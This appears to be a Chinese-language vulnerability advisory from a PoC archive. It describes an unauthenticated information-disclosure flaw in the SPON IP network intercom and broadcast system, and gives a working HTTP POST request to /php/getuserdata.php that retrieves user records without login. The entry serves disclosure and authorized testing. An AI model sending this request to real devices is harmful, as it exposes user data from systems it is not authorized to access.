---
title: 世邦通信SPON IP网络对讲广播系统 /php/getuserdata.php 信息泄露漏洞
cve: ''
severity: 中危
type: 信息泄露
vendor: ''
product: 世邦通信SPON IP
published: '2025-11-28'
poc: Public
language: http
source: https://gobysec.net/updates#Shinecon
biupoc_url: https://poc.biu.life/ti/5XWxx-gU9w12yVSGitFmJ3NjxcHCYxNMVyCkR8LSJXt5co58a_Xhsgk1t7-XKNK98TjBCgaEm2nTfKv9rgXL-a_aYaaEbNnnDKDUeHyyFTyCkt6nSPOEAbxPlU08pnrzYY5BQ5EZTYyKwEjS1D0
references:
- https://blog.csdn.net/qq_36618918/article/details/135505868
- https://www.ddpoc.com/DVB-2024-5979.html
- https://www.ddpoc.com/DVB-2024-6255.html
- https://buaq.net/go-214410.html
- https://github.com/chainreactors/picker/issues/1068
---

# 世邦通信SPON IP网络对讲广播系统 /php/getuserdata.php 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5XWxx-gU9w12yVSGitFmJ3NjxcHCYxNMVyCkR8LSJXt5co58a_Xhsgk1t7-XKNK98TjBCgaEm2nTfKv9rgXL-a_aYaaEbNnnDKDUeHyyFTyCkt6nSPOEAbxPlU08pnrzYY5BQ5EZTYyKwEjS1D0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：信息泄露
- **影响产品**：世邦通信SPON IP
- **收录日期**：2025-11-28
- **PoC 状态**：Public

## 描述

世邦通信SPON IP网络对讲广播系统是一款集对讲、广播、报警于一体的IP音视频系统。在其某个或多个版本的Web管理平台中，存在一个名为&nbsp;getuserdata.php的接口。该接口本应用于获取系统用户数据，但由于缺乏有效的身份验证和授权机制，导致攻击者无需登录即可直接访问此接口

## PoC

```http
POST /php/getuserdata.php HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

jsondata[pageIndex]=0&jsondata[pageCount]=30
```

独立文件：[`pocs/2025/2025_世邦通信spon-ip网络对讲广播系统-php-getuserdata-php-信息泄露漏洞.http`](../../pocs/2025/2025_世邦通信spon-ip网络对讲广播系统-php-getuserdata-php-信息泄露漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Shinecon
- https://blog.csdn.net/qq_36618918/article/details/135505868
- https://www.ddpoc.com/DVB-2024-5979.html
- https://www.ddpoc.com/DVB-2024-6255.html
- https://buaq.net/go-214410.html
- https://github.com/chainreactors/picker/issues/1068
